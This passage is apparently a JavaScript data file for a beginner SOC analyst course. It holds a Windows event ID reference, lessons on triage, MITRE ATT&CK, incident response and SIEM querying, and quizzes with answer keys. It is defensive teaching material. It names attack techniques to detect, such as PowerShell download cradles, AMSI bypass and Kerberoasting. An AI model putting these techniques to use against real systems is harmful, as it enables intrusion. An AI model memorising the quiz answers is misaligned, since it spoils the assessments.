/* SOC L1 track, part 1: inside the SOC + logs & SIEM. Also holds the Windows event ID data used by widgets and the chatbot. */
ATLAS.eventIds = [
  // [id, log, name, why it matters, what to check, ATT&CK]
  [4624, 'Security', 'Successful logon', 'Someone got in. On its own it is normal; after many 4625s, from a new country, or with logon type 10 from the internet, it is a red flag.', 'Logon type, source IP / workstation, account, time of day, what happened next (4672, 4688).', 'T1078 Valid Accounts'],
  [4625, 'Security', 'Failed logon', 'Wrong password or unknown user. Dozens in a few minutes = brute force; one failure per many users = password spraying.', 'Count per source IP and per user, Sub Status (0xC000006A wrong password, 0xC0000064 no such user), logon type, any 4624 right after.', 'T1110 Brute Force'],
  [4634, 'Security', 'Logoff', 'Closes a session. Useful to measure how long someone stayed logged in.', 'Match the Logon ID with the 4624 that started the session.', ''],
  [4648, 'Security', 'Logon with explicit credentials', 'Someone typed or passed different credentials (runas, scripts, some lateral movement tools).', 'Which account was used, target server, the process that did it.', 'T1078 / T1021'],
  [4672, 'Security', 'Special privileges assigned (admin logon)', 'An admin-level account just logged on. Fine for IT staff; suspicious for a user who is never admin or at 3 AM.', 'Account, time, the 4624 just before it.', 'T1078.002 Domain Accounts'],
  [4688, 'Security', 'New process created', 'Shows every program that starts (needs auditing turned on; command line needs an extra policy).', 'Parent process, command line (look for -enc, downloads, LOLBins), user.', 'T1059 Command and Scripting'],
  [4697, 'Security', 'Service installed', 'Attackers install services for persistence or to run tools as SYSTEM (PsExec does this).', 'Service name, file path (Temp or Users folders = bad), account.', 'T1543.003 Windows Service'],
  [7045, 'System', 'New service installed', 'Same idea as 4697 but in the System log. Random names like "aBcD12" or paths in C:\\Users are classic.', 'Image path, start type, who installed it.', 'T1543.003 Windows Service'],
  [4698, 'Security', 'Scheduled task created', 'A favourite persistence trick: run my malware every logon or every hour.', 'Task name, command it runs, author, trigger.', 'T1053.005 Scheduled Task'],
  [4720, 'Security', 'User account created', 'A new account appeared. Attackers create backdoor users.', 'Who created it, was there a ticket, is it added to a group next (4732/4728)?', 'T1136 Create Account'],
  [4722, 'Security', 'User account enabled', 'A disabled account was turned back on, sometimes an old leaver account reused by an attacker.', 'Who enabled it and why.', 'T1078'],
  [4724, 'Security', 'Password reset attempt', 'An admin reset someone else\'s password. Help-desk social engineering ends here.', 'Who reset whose password, ticket number.', 'T1098 Account Manipulation'],
  [4728, 'Security', 'Member added to a global security group', 'Someone was added to a domain group, maybe Domain Admins.', 'Group name, who added, ticket.', 'T1098'],
  [4732, 'Security', 'Member added to a local security group', 'Someone was added to a local group, often Administrators.', 'Group name, the account added, who did it.', 'T1098'],
  [4738, 'Security', 'User account changed', 'Attributes changed (for example "password never expires").', 'Which attribute changed, by whom.', 'T1098'],
  [4740, 'Security', 'Account locked out', 'Too many wrong passwords. Can be brute force, or a phone with an old saved password.', 'Caller computer name (source), how often it repeats.', 'T1110'],
  [4768, 'Security', 'Kerberos TGT requested', 'A user asked the domain controller for a ticket-granting ticket (a normal logon on a domain).', 'Unusual source IPs, failure codes, accounts without pre-auth (AS-REP roasting).', 'T1558.004 AS-REP Roasting'],
  [4769, 'Security', 'Kerberos service ticket requested', 'Normal all day. Many requests with encryption type 0x17 (RC4) from one user in a short time = Kerberoasting.', 'Ticket encryption type, service names, volume per user.', 'T1558.003 Kerberoasting'],
  [4771, 'Security', 'Kerberos pre-authentication failed', 'Wrong password on a domain logon, seen on the domain controller.', 'Count per account and source, failure code 0x18 = bad password.', 'T1110'],
  [4776, 'Security', 'NTLM credential validation', 'The DC checked an NTLM login. Lots of failures = brute force over NTLM; also seen with pass-the-hash.', 'Source workstation, error code, volume.', 'T1550.002 Pass the Hash'],
  [1102, 'Security', 'Security log cleared', 'Somebody wiped the evidence. Almost never legitimate on a server outside a planned change.', 'Who cleared it, from which logon session, what happened right before.', 'T1070.001 Clear Windows Event Logs'],
  [104, 'System', 'System log cleared', 'Same as 1102 for the System log.', 'Account, time, change ticket.', 'T1070.001'],
  [4719, 'Security', 'Audit policy changed', 'Turning auditing off blinds the SOC.', 'Who changed it and what was switched off.', 'T1562.002 Disable Windows Event Logging'],
  [5140, 'Security', 'Network share accessed', 'Someone opened a share such as C$ or ADMIN$. Admin shares are used for lateral movement.', 'Share name, source IP, account.', 'T1021.002 SMB/Admin Shares'],
  [4104, 'PowerShell/Operational', 'PowerShell script block logged', 'Shows the actual PowerShell code that ran, even if it was encoded. Gold for analysts.', 'Download cradles (IEX, DownloadString), AMSI bypass, Base64 blobs.', 'T1059.001 PowerShell'],
  [1116, 'Defender/Operational', 'Defender detected malware', 'Antivirus found something.', 'Threat name, file path, was it cleaned (1117)? Why was it there?', ''],
  [5001, 'Defender/Operational', 'Real-time protection disabled', 'Attackers switch AV off before running tools.', 'Who or what disabled it, what ran next.', 'T1562.001 Disable or Modify Tools']
];

ATLAS.logonTypes = [
  [2, 'Interactive', 'Typed at the keyboard of that machine'],
  [3, 'Network', 'Accessed over the network (file shares, net use, most lateral movement)'],
  [4, 'Batch', 'Scheduled task'],
  [5, 'Service', 'A service started under that account'],
  [7, 'Unlock', 'Unlocked the screen'],
  [8, 'NetworkCleartext', 'Password sent in clear text (old IIS basic auth). Investigate'],
  [9, 'NewCredentials', 'runas /netonly. Also how pass-the-hash tools often show up'],
  [10, 'RemoteInteractive', 'RDP (Remote Desktop). From the internet = high risk'],
  [11, 'CachedInteractive', 'Logged on with cached domain credentials (laptop off the network)']
];

ATLAS.section({
  id: 'soc1', track: 'soc', code: 'SOC 1', color: 'rose', title: 'Inside the SOC', short: 'SOC 1 · Inside the SOC',
  blurb: 'What a Security Operations Centre is, what an L1 analyst does all day, and the three frameworks every interview asks about.',
  lessons: [
    {
      id: 'soc-day', title: 'What a SOC L1 analyst really does', tag: 'SOC 1.1', level: 'Beginner', time: '12 min', mock: 'soc',
      chips: ['SOC tiers', 'shift life', 'MTTD / MTTR'],
      blocks: [
        { type: 'lead', text: 'A SOC is the **CCTV control room** of a company. Thousands of cameras (logs) feed screens. Most footage is boring. The L1 analyst watches the alarms, checks each one quickly, closes the boring ones and calls the supervisor (L2) when something real is happening.' },
        { type: 'cards', title: 'Who sits in a SOC', items: [
          ['🎧', 'L1 analyst (you)', 'Watches the alert queue, triages, enriches, closes or escalates. Writes clear tickets. Follows playbooks.'],
          ['🔎', 'L2 analyst / incident responder', 'Takes escalations, digs deeper across hosts, scopes the incident, leads containment.'],
          ['🧠', 'L3 / threat hunter', 'Hunts for attacks no alert caught, reverse-engineers malware, does forensics.'],
          ['🛠', 'Detection engineer', 'Writes and tunes the rules that create alerts. Fewer false positives = happier L1s.'],
          ['🛰', 'Threat intel analyst', 'Tracks attacker groups and feeds fresh IOCs and TTPs into the tools.'],
          ['📋', 'SOC manager', 'Owns SLAs, shifts, metrics and reporting to the CISO.']
        ] },
        { type: 'steps', title: 'A normal 9-hour shift', items: [
          ['Handover', 'Read the last shift\'s notes: open incidents, anything to watch.'],
          ['Queue', 'Open the SIEM / ticket queue. Highest severity first.'],
          ['Triage', 'For each alert: what fired, on which user/host, is it real?'],
          ['Enrich', 'Check IP/domain/hash reputation, user history, asset owner.'],
          ['Decide', 'Close as false positive / benign, or escalate as a true positive.'],
          ['Document', 'Write what you checked and why you decided. Every time.'],
          ['Handover', 'Leave clean notes for the next shift.']
        ] },
        { type: 'table', title: 'The tools on an L1 desk', head: ['Type', 'What it does', 'Names you will see in job ads'], rows: [
          ['SIEM', 'Collects all logs in one place, runs detection rules, creates alerts', 'Splunk, Microsoft Sentinel, IBM QRadar, **Wazuh**, Elastic, Google SecOps'],
          ['EDR / XDR', 'Agent on every laptop/server: sees processes, can isolate a machine', 'CrowdStrike Falcon, Microsoft Defender for Endpoint, SentinelOne'],
          ['SOAR', 'Automates boring steps (enrich, block, ticket)', 'Cortex XSOAR, Splunk SOAR, Tines, Sentinel playbooks'],
          ['Ticketing', 'Where every alert and decision is recorded', 'ServiceNow, Jira, TheHive'],
          ['Threat intel', 'Reputation of IPs, domains, files', 'VirusTotal, AbuseIPDB, URLScan, OTX'],
          ['Email security', 'Phishing reports, message trace, purge', 'Defender for Office 365, Proofpoint, Mimecast']
        ] },
        { type: 'table', title: 'Numbers your manager cares about', head: ['Metric', 'Meaning', 'Plain English'], rows: [
          ['MTTD', 'Mean time to detect', 'How long the attacker was inside before we noticed'],
          ['MTTA', 'Mean time to acknowledge', 'How fast an L1 picked up the alert'],
          ['MTTR', 'Mean time to respond / resolve', 'How fast we contained and fixed it'],
          ['SLA', 'Service level agreement', 'Example: critical alerts picked up in 15 min, high in 30 min'],
          ['FP rate', 'False positive rate', 'How noisy the rules are. High FP rate = alert fatigue']
        ] },
        { type: 'story', title: 'Target, 2013', text: 'Target\'s malware detection tool raised alerts about the attackers\' tools, and the monitoring team in Bangalore flagged them to head office. The alerts were not acted on. About 40 million card numbers were stolen. The lesson every SOC repeats: an alert nobody follows up is the same as no alert. Clear escalation beats clever tools.' },
        { type: 'exam', title: 'Interview hooks', items: ['"L1 triages and escalates, L2 investigates and contains, L3 hunts and does forensics."', 'Know one SIEM by name and one thing you did in it (for you: **Wazuh** alerts and agents).', 'Say "I document every decision so the next analyst can follow my reasoning."'] }
      ],
      quiz: [
        { q: 'What is the main job of an L1 SOC analyst?', o: ['Write malware', 'Triage alerts, close or escalate them, and document why', 'Design the network', 'Fix servers'], a: 1, why: 'L1 = first look at every alert. Speed plus good notes.' },
        { q: 'MTTD measures…', o: ['How long until the attacker is noticed', 'How many tickets were closed', 'Disk space', 'Password strength'], a: 0, why: 'Mean Time To Detect. Lower is better.' },
        { q: 'Which tool can isolate an infected laptop from the network with one click?', o: ['Firewall log', 'EDR', 'Ticketing tool', 'DNS'], a: 1, why: 'EDR agents can cut a host off while keeping it talking to the EDR console.' }
      ]
    },
    {
      id: 'soc-triage', title: 'Alert triage: true, false or benign?', tag: 'SOC 1.2', level: 'Beginner', time: '15 min', mock: 'soc',
      chips: ['TP / FP / BTP', 'the 5 Ws', 'alert fatigue'],
      blocks: [
        { type: 'lead', text: 'Your kitchen smoke alarm goes off. Is the house on fire, or did someone burn the toast? **Triage** is answering that question fast, with evidence, for every alarm. Most alarms are toast. Your job is to never miss the real fire.' },
        { type: 'table', title: 'The four verdicts', head: ['Verdict', 'What it means', 'Smoke alarm example', 'SOC example'], rows: [
          ['✅ True positive (TP)', 'Alert fired and it IS malicious', 'Real fire', 'Login from a Russian VPS after 40 failures, then an inbox forwarding rule'],
          ['🟢 Benign true positive', 'Alert is technically right, but the activity is expected and allowed', 'Fire drill with real smoke', 'Port scan alert from the company\'s own vulnerability scanner during its scheduled window'],
          ['⚪ False positive (FP)', 'Alert fired but the thing it claims did not happen', 'Steam from the shower', '"Impossible travel" that is really the corporate VPN exiting in another country'],
          ['🔴 False negative (FN)', 'Something bad happened and NO alert fired', 'Fire, no alarm', 'Attacker used a valid password at normal hours. Found later by a hunter']
        ] },
        { type: 'steps', title: 'The triage loop (do this for every alert)', items: [
          ['Read', 'Which rule fired? What exactly does it detect?'],
          ['Context', 'Who (user), what (host, process), where (IP, country), when (time, business hours?).'],
          ['Enrich', 'Reputation of IP/domain/hash, user\'s normal behaviour, asset owner and criticality.'],
          ['Scope', 'Is it only this host/user, or are others seeing the same thing?'],
          ['Decide', 'TP → escalate. FP / benign → close with reason, suggest tuning.'],
          ['Write it down', 'Evidence, verdict, actions, recommendation.']
        ] },
        { type: 'widget', name: 'verdict' },
        { type: 'vs', title: 'Good L1 vs risky L1', a: { h: 'Risky habits', items: ['Closes alerts because "it\'s always noisy"', 'Trusts the user\'s word without checking', 'Escalates everything without enrichment', 'Notes say only "checked, FP"'] }, b: { h: 'Good habits', items: ['Checks at least 2 sources before closing', 'Confirms with the asset owner or a ticket', 'Escalates with evidence and a clear ask', 'Notes say what was checked, what was found, why the verdict'] } },
        { type: 'note', text: '**Alert fatigue** is real: when 95% of alerts are noise, people stop looking. The fix is not to work faster, it is to report noisy rules so the detection engineer can **tune** them (add exclusions, raise thresholds).' },
        { type: 'exam', title: 'Interview hooks', items: ['Define TP, FP, benign TP and FN with one example each. This question comes up in almost every SOC interview.', 'Always mention **enrichment** and **documentation** in your triage answer.', 'Which is worse, FP or FN? FN, because nobody is even looking.'] }
      ],
      quiz: [
        { q: 'A port-scan alert fires from the company\'s approved Nessus server during its scheduled scan window. Verdict?', o: ['True positive', 'Benign true positive', 'False negative', 'Escalate to CISO'], a: 1, why: 'The scan really happened (alert is accurate) but it is authorised.' },
        { q: 'An attacker logs in with a stolen password and no alert fires. This is a…', o: ['False positive', 'True negative', 'False negative', 'Benign positive'], a: 2, why: 'Bad thing happened, no alarm = false negative. The most dangerous kind.' },
        { q: 'What should you do with a rule that creates 200 false positives a day?', o: ['Ignore it silently', 'Delete the SIEM', 'Report it for tuning with examples of the false positives', 'Escalate each one'], a: 2, why: 'Tuning is how SOCs fight alert fatigue.' }
      ]
    },
    {
      id: 'soc-frameworks', title: 'Kill chain, MITRE ATT&CK and the Pyramid of Pain', tag: 'SOC 1.3', level: 'Beginner', time: '18 min', mock: 'soc',
      chips: ['kill chain', 'ATT&CK tactics', 'Pyramid of Pain'],
      blocks: [
        { type: 'lead', text: 'Frameworks are **maps of how attacks unfold**. The kill chain is the story in 7 chapters. MITRE ATT&CK is the encyclopaedia of every move attackers really make. The Pyramid of Pain tells you which clues hurt the attacker most when you block them.' },
        { type: 'steps', title: 'Lockheed Martin Cyber Kill Chain (2011)', items: [
          ['Reconnaissance', 'Study the target: LinkedIn, websites, scans.'],
          ['Weaponization', 'Build the bait: a Word file with a macro.'],
          ['Delivery', 'Send it: email, USB, website.'],
          ['Exploitation', 'Victim opens it, code runs.'],
          ['Installation', 'Malware makes itself permanent.'],
          ['Command & Control', 'Malware calls home for orders.'],
          ['Actions on objectives', 'Steal data, encrypt files, spy.']
        ] },
        { type: 'widget', name: 'killorder' },
        { type: 'table', title: 'MITRE ATT&CK: the 14 enterprise tactics (the "why" of each step)', head: ['Tactic', 'Attacker goal in plain English', 'Example technique'], rows: [
          ['Reconnaissance', 'Learn about you', 'T1595 Active Scanning'],
          ['Resource Development', 'Get tools, domains, servers ready', 'T1583 Acquire Infrastructure'],
          ['Initial Access', 'Get the first foothold', 'T1566 Phishing, T1190 Exploit Public-Facing App'],
          ['Execution', 'Run their code', 'T1059.001 PowerShell'],
          ['Persistence', 'Survive a reboot', 'T1053.005 Scheduled Task, T1547.001 Run keys'],
          ['Privilege Escalation', 'Become admin/SYSTEM', 'T1068 Exploit for Privilege Escalation'],
          ['Defense Evasion', 'Hide from AV and the SOC', 'T1070.001 Clear Event Logs, T1027 Obfuscation'],
          ['Credential Access', 'Steal passwords and hashes', 'T1003.001 LSASS dump, T1110 Brute Force'],
          ['Discovery', 'Look around inside', 'T1087 Account Discovery, T1046 Network Service Discovery'],
          ['Lateral Movement', 'Hop to other machines', 'T1021.001 RDP, T1550.002 Pass the Hash'],
          ['Collection', 'Gather the juicy data', 'T1005 Data from Local System'],
          ['Command and Control', 'Talk to the compromised hosts', 'T1071.001 Web Protocols'],
          ['Exfiltration', 'Send data out', 'T1567.002 Exfiltration to Cloud Storage'],
          ['Impact', 'Cause damage', 'T1486 Data Encrypted for Impact (ransomware)']
        ] },
        { type: 'note', text: '**Tactic** = the goal (why). **Technique** = how (T1059). **Sub-technique** = the exact flavour (T1059.001 = PowerShell). **Procedure** = how one specific group did it. Together: TTPs.' },
        { type: 'widget', name: 'pyramid' },
        { type: 'tools', items: [['ATT&CK Navigator', 'Colour the matrix to show what your SOC can detect and where the gaps are.', 'mitre-attack.github.io/attack-navigator'], ['Atomic Red Team', 'Small safe tests for each technique, to check your alerts fire (lab only).', 'Invoke-AtomicTest T1059.001'], ['Sigma rules', 'Detection rules written once, converted to Splunk/Sentinel/Elastic queries.', 'sigma convert -t splunk rule.yml']] },
        { type: 'exam', title: 'Interview hooks', items: ['"Map this phishing incident to ATT&CK": Initial Access (T1566) → Execution (T1204 user opens file, T1059 PowerShell) → Persistence → C2 (T1071) → Impact or Exfiltration.', 'Pyramid of Pain order, bottom to top: **hash, IP, domain, network/host artifacts, tools, TTPs**.', 'Why does blocking a hash barely help? Change one byte, new hash.'] }
      ],
      quiz: [
        { q: 'In MITRE ATT&CK, "Credential Access" is a…', o: ['Technique', 'Tactic', 'Procedure', 'Tool'], a: 1, why: 'Tactics are the goals (columns). Techniques like T1003 sit under them.' },
        { q: 'Which indicator causes the attacker the MOST pain when you detect it?', o: ['File hash', 'IP address', 'Domain name', 'TTPs (their behaviour)'], a: 3, why: 'Changing how you operate is hard. Changing a hash takes seconds.' },
        { q: 'Kill chain: the malware calls out to the attacker\'s server for instructions. Which stage?', o: ['Delivery', 'Installation', 'Command & Control', 'Weaponization'], a: 2, why: 'C2 = the implant phoning home.' },
        { q: 'T1059.001 is…', o: ['A tactic', 'A sub-technique (PowerShell under Command and Scripting Interpreter)', 'A CVE', 'An event ID'], a: 1, why: 'The .001 marks a sub-technique.' }
      ]
    },
    {
      id: 'soc-ir', title: 'Incident response: from alert to lessons learned', tag: 'SOC 1.4', level: 'Beginner', time: '14 min', mock: 'soc',
      chips: ['NIST 800-61', 'PICERL', 'severity', 'containment'],
      blocks: [
        { type: 'lead', text: 'An incident is a **house fire**, not a smoke alarm. Incident response is the fire brigade drill: get ready before, spot it, stop it spreading, put it out, rebuild, then ask "how did it start?" so it never happens again.' },
        { type: 'steps', title: 'The classic lifecycle interviewers still ask (NIST SP 800-61 Rev. 2)', items: [
          ['Preparation', 'Playbooks, tools, contacts, logging turned on, practice drills.'],
          ['Detection & Analysis', 'Alert fires, triage, confirm it is real, decide severity.'],
          ['Containment, Eradication & Recovery', 'Stop the spread, remove the attacker, restore safely.'],
          ['Post-incident activity', 'Lessons learned, fix root cause, update rules.']
        ] },
        { type: 'note', text: '**What\'s new:** NIST published **SP 800-61 Rev. 3** in April 2025. It drops the 4-box circle and maps incident response onto the **NIST CSF 2.0 functions** (Govern, Identify, Protect, Detect, Respond, Recover), so response is part of overall risk management. In interviews, explain the classic phases, then mention Rev. 3. SANS uses six steps, **PICERL**: Preparation, Identification, Containment, Eradication, Recovery, Lessons learned.' },
        { type: 'table', title: 'Severity: how loud to shout', head: ['Level', 'Example', 'Typical response time'], rows: [
          ['P1 Critical', 'Ransomware spreading, domain admin compromised, live data theft', 'Immediately, call the on-call L2/IR lead'],
          ['P2 High', 'Malware running on one laptop, confirmed account takeover', '≤ 30 min'],
          ['P3 Medium', 'Phishing email clicked but no credentials entered', '≤ 4 hours'],
          ['P4 Low', 'Blocked port scan from the internet', 'Next business day / informational']
        ] },
        { type: 'vs', title: 'What L1 usually can and cannot do', a: { h: 'Usually allowed (per playbook)', items: ['Isolate a host through EDR', 'Block an IP, domain or hash', 'Purge a phishing email from mailboxes', 'Disable an account / revoke sessions when the playbook says so', 'Collect evidence (screenshots, logs)'] }, b: { h: 'Escalate instead', items: ['Wiping or re-imaging machines', 'Talking to the press or the attacker', 'Paying anything, ever', 'Changing firewall rules for the whole company', 'Confronting an employee suspected of insider theft'] } },
        { type: 'list', title: 'Golden rules during an incident', items: ['**Isolate, don\'t power off**: memory holds evidence (running malware, keys).', 'Keep a **timeline** with UTC timestamps from minute one.', 'Use a separate channel if email may be compromised.', 'Preserve evidence before cleaning (chain of custody).', 'Communicate facts, not guesses.'] },
        { type: 'story', title: 'Maersk and NotPetya, 2017', text: 'NotPetya wiped tens of thousands of PCs and servers, including nearly every domain controller, at the shipping giant Maersk within hours. One domain controller in Ghana survived only because a power cut had knocked it offline. It was flown to London to rebuild the company. Lesson: offline backups and a tested recovery plan are part of incident response.' },
        { type: 'exam', title: 'Interview hooks', items: ['Name the phases in order. Then add: "NIST Rev. 3 (2025) maps this to CSF 2.0".', 'Containment before eradication: stop the bleeding, then remove the cause.', 'Lessons learned is not optional; it is how detection improves.'] }
      ],
      quiz: [
        { q: 'A laptop is running ransomware. As L1 with EDR access, what do you do first (per a typical playbook)?', o: ['Power it off', 'Isolate it with EDR and escalate', 'Email the user', 'Wait for the morning shift'], a: 1, why: 'Isolation stops the spread and keeps memory evidence.' },
        { q: 'Which phase includes "fix the root cause and update the detection rules"?', o: ['Preparation', 'Detection', 'Post-incident activity / lessons learned', 'Containment'], a: 2, why: 'After the fire is out, find out why it started.' },
        { q: 'NIST SP 800-61 Rev. 3 (2025) aligns incident response with…', o: ['OWASP Top 10', 'NIST CSF 2.0 functions', 'PCI DSS', 'ISO 9001'], a: 1, why: 'Govern, Identify, Protect, Detect, Respond, Recover.' }
      ]
    }
  ]
});

ATLAS.section({
  id: 'soc2', track: 'soc', code: 'SOC 2', color: 'amber', title: 'Logs & SIEM', short: 'SOC 2 · Logs & SIEM',
  blurb: 'Logs are the CCTV footage of IT. Learn to read them, know the Windows event IDs by heart, and query a SIEM.',
  lessons: [
    {
      id: 'soc-logs', title: 'Logs 101: reading the evidence', tag: 'SOC 2.1', level: 'Beginner', time: '14 min',
      chips: ['log sources', 'fields', 'time zones'],
      blocks: [
        { type: 'lead', text: 'A log is one line of **diary**: "At 02:14, user ravi failed to log in from 203.0.113.77". Every device keeps a diary. Analysts read many diaries side by side to rebuild what happened.' },
        { type: 'cards', title: 'Where logs come from', items: [
          ['🪟', 'Windows Security log', 'Logons, new accounts, group changes, log clearing. Event IDs.'],
          ['🔬', 'Sysmon / EDR', 'Every process, its parent, command line, network connection.'],
          ['🐧', 'Linux auth.log / secure', 'SSH logins, sudo use. `/var/log/auth.log`'],
          ['🌐', 'Web server logs', 'Every request: IP, URL, status code, user agent.'],
          ['🧱', 'Firewall / proxy', 'Allowed and blocked connections, websites visited.'],
          ['📖', 'DNS logs', 'Which domains each machine looked up. Great for spotting C2.'],
          ['☁️', 'Cloud audit logs', 'AWS CloudTrail, Microsoft Entra ID sign-in logs, Google Workspace.'],
          ['✉️', 'Email gateway', 'Senders, attachments, verdicts, who received what.']
        ] },
        { type: 'widget', name: 'logparse' },
        { type: 'table', title: 'The fields you look for first', head: ['Field', 'Why'], rows: [
          ['Timestamp + time zone', 'Build the timeline. Convert everything to **UTC** or you will mix up the order.'],
          ['Source IP / host', 'Where it came from. Internal or internet? Known asset?'],
          ['User / account', 'Who. Service account, admin, normal user, leaver?'],
          ['Action + result', 'Login success/failure, allowed/blocked, 200/404/500.'],
          ['Process / command line', 'What ran. The single richest field on endpoints.'],
          ['Destination', 'Where it went: IP, port, domain, URL.']
        ] },
        { type: 'term', title: 'Reading logs on Linux', host: 'analyst@lab: ~', lines: [
          ['sudo grep "Failed password" /var/log/auth.log | tail -3', 'Dec  2 02:14:01 web01 sshd[912]: Failed password for root from 203.0.113.77 port 51234 ssh2\nDec  2 02:14:03 web01 sshd[912]: Failed password for root from 203.0.113.77 port 51240 ssh2\nDec  2 02:14:05 web01 sshd[915]: Failed password for invalid user admin from 203.0.113.77 port 51242 ssh2', 'SSH brute force. Note "invalid user" = username does not exist.'],
          ['sudo grep "Failed password" /var/log/auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -rn | head', '    412 from 203.0.113.77\n      3 from 10.0.0.15', 'Count failures per IP: the classic one-liner.'],
          ['sudo journalctl -u ssh --since "1 hour ago"', '', 'Same idea on systemd machines.'],
          ['sudo last -a | head -5', '', 'Successful logins (from /var/log/wtmp). Did the attacker get in?']
        ] },
        { type: 'note', warn: true, text: 'Logs only help if they exist. Common gaps: process command-line auditing off, PowerShell logging off, logs kept only 7 days, cloud logs never sent to the SIEM. Mention "log coverage" in interviews and you sound like an L2.' }
      ],
      quiz: [
        { q: 'Why convert all timestamps to UTC?', o: ['It looks professional', 'So events from different systems line up in the right order', 'UTC logs are smaller', 'SIEMs only read UTC'], a: 1, why: 'Servers in different zones (IST, UTC, EST) would scramble the timeline.' },
        { q: 'Which log would show which domains a laptop looked up?', o: ['DNS logs', 'Printer logs', 'BIOS', 'auth.log'], a: 0, why: 'DNS logs reveal C2 domains and phishing sites.' },
        { q: 'In auth.log, "Failed password for invalid user admin" means…', o: ['Wrong password for a real user', 'The username "admin" does not exist on the box', 'The login worked', 'The disk is full'], a: 1, why: '"invalid user" = guessing usernames, typical of bots.' }
      ]
    },
    {
      id: 'soc-winlogs', title: 'Windows event IDs every analyst knows', tag: 'SOC 2.2', level: 'Intermediate', time: '18 min', mock: 'soc',
      chips: ['4624 / 4625', 'logon types', '1102', 'Kerberoasting'],
      blocks: [
        { type: 'lead', text: 'Windows writes a numbered event for everything important. Learn about 15 numbers and you can read most Windows attacks like a comic strip: **4625 4625 4625 → 4624 → 4672 → 4720 → 4732 → 1102** = brute force, got in as admin, made a backdoor user, made it admin, wiped the logs.' },
        { type: 'widget', name: 'eventid' },
        { type: 'table', title: 'Logon types inside 4624 / 4625', head: ['Type', 'Name', 'Meaning'], rows: ATLAS.logonTypes.map(r => [String(r[0]), r[1], r[2]]) },
        { type: 'table', title: '4625 Sub Status codes (why the login failed)', head: ['Code', 'Meaning', 'What it suggests'], rows: [
          ['0xC000006A', 'Correct user, wrong password', 'Brute force on a real account, or user typo'],
          ['0xC0000064', 'User does not exist', 'Username guessing / spraying from a list'],
          ['0xC0000234', 'Account locked out', 'Already tripped the lockout'],
          ['0xC0000072', 'Account disabled', 'Someone trying a leaver\'s account'],
          ['0xC0000071', 'Password expired', 'Often a service account after a password change'],
          ['0xC000006F', 'Outside allowed logon hours', 'Policy block']
        ] },
        { type: 'term', title: 'Pull events yourself (PowerShell, run as admin)', host: 'PS C:\\> ', lines: [
          ["Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 5 | Format-List TimeCreated, Message", '', 'Last 5 failed logons with full detail.'],
          ["Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} | Where-Object { $_.Properties[8].Value -eq 10 } | Select-Object -First 5", '', 'RDP logons only (logon type is field 8 in 4624).'],
          ['wevtutil qe Security /q:"*[System[(EventID=1102)]]" /c:3 /f:text', '', 'Was the Security log cleared? Built-in, works without PowerShell.']
        ] },
        { type: 'list', title: 'Attack patterns written in event IDs', items: [
          '**Brute force**: many 4625 (0xC000006A) for one user from one IP, maybe 4740 lockout.',
          '**Password spraying**: one or two 4625 for MANY users from one IP, slow and low.',
          '**Success after failures**: a run of 4625 then a 4624 from the same IP. Escalate.',
          '**RDP from the internet**: 4624 logon type 10 with a public source IP.',
          '**Backdoor admin**: 4720 (user created) + 4732 (added to Administrators) without a ticket.',
          '**Persistence**: 4698 scheduled task or 7045 / 4697 new service with a strange path.',
          '**Kerberoasting**: a burst of 4769 from one account asking for many services with RC4 (0x17).',
          '**Covering tracks**: 1102 or 104 log cleared, 4719 audit policy changed.'
        ] },
        { type: 'note', text: 'Enable these for better visibility: "Audit Process Creation" + "Include command line in process creation events" (4688), PowerShell **Script Block Logging** (4104), and **Sysmon**. Without them, many attacks leave almost no trace.' }
      ],
      quiz: [
        { q: 'You see 4624 with logon type 10 from 185.x.x.x (internet). What happened?', o: ['Someone unlocked their screen', 'A successful RDP login from the internet', 'A scheduled task ran', 'A failed login'], a: 1, why: 'Type 10 = RemoteInteractive (RDP). From the internet, that is high risk.' },
        { q: 'Event 1102 means…', o: ['User created', 'Security audit log cleared', 'Service installed', 'Logoff'], a: 1, why: 'Clearing logs is classic defense evasion (T1070.001).' },
        { q: 'One IP produces one 4625 each for 300 different usernames. This looks like…', o: ['Brute force on one user', 'Password spraying', 'Kerberoasting', 'Normal behaviour'], a: 1, why: 'Spraying = one common password tried against many accounts to avoid lockouts.' },
        { q: '4720 followed by 4732 on a server with no change ticket suggests…', o: ['A backdoor account was created and made local admin', 'A printer was installed', 'A backup ran', 'A patch was applied'], a: 0, why: 'Create account → add to Administrators = persistence.' }
      ]
    },
    {
      id: 'soc-siem', title: 'SIEM: one screen for every log', tag: 'SOC 2.3', level: 'Intermediate', time: '18 min', mock: 'soc',
      chips: ['Splunk SPL', 'Sentinel KQL', 'Wazuh', 'correlation'],
      blocks: [
        { type: 'lead', text: 'A SIEM is the **air traffic control tower**. Every plane (device) radios in (sends logs). The tower puts them all on one radar, and rules sound an alarm when two planes get too close (a correlation rule).' },
        { type: 'steps', title: 'How a SIEM works', items: [
          ['Collect', 'Agents and forwarders ship logs (Wazuh agent, Splunk forwarder, syslog).'],
          ['Parse', 'Split each line into fields: user, src_ip, event_id.'],
          ['Normalise', 'Same name for the same thing from different tools (ECS, CIM, ASIM).'],
          ['Store & index', 'Searchable for months (retention costs money).'],
          ['Correlate', 'Rules join events: "10 failures then a success from the same IP within 5 min".'],
          ['Alert', 'Create a ticket with severity for L1.']
        ] },
        { type: 'widget', name: 'queries' },
        { type: 'table', title: 'Same question, three query languages', head: ['Question', 'Splunk SPL', 'Sentinel KQL'], rows: [
          ['Filter', '`index=wineventlog EventCode=4625`', '`SecurityEvent | where EventID == 4625`'],
          ['Count per IP', '`| stats count by src_ip`', '`| summarize count() by IpAddress`'],
          ['Threshold', '`| where count > 10`', '`| where count_ > 10`'],
          ['Sort', '`| sort - count`', '`| order by count_ desc`'],
          ['Pick columns', '`| table _time, user, src_ip`', '`| project TimeGenerated, Account, IpAddress`'],
          ['Time window', 'time picker or `earliest=-24h`', '`| where TimeGenerated > ago(24h)`']
        ] },
        { type: 'tools', items: [
          ['Wazuh', 'Free open-source SIEM + XDR. Agents on Windows/Linux, rules with levels 0-15, File Integrity Monitoring, vulnerability detection. You have used it. Say so.', 'rule.level >= 10'],
          ['Splunk', 'The most common SIEM in job ads. Free trial and the Boss of the SOC (BOTS) datasets to practise.', 'index=* | stats count by sourcetype'],
          ['Microsoft Sentinel', 'Cloud SIEM in Azure, uses KQL. Pairs with Defender XDR. Very common in Microsoft-heavy companies and MSSPs.', 'SigninLogs | take 10'],
          ['Elastic Security', 'ELK stack with detection rules, open source core.', 'event.code: "4625"'],
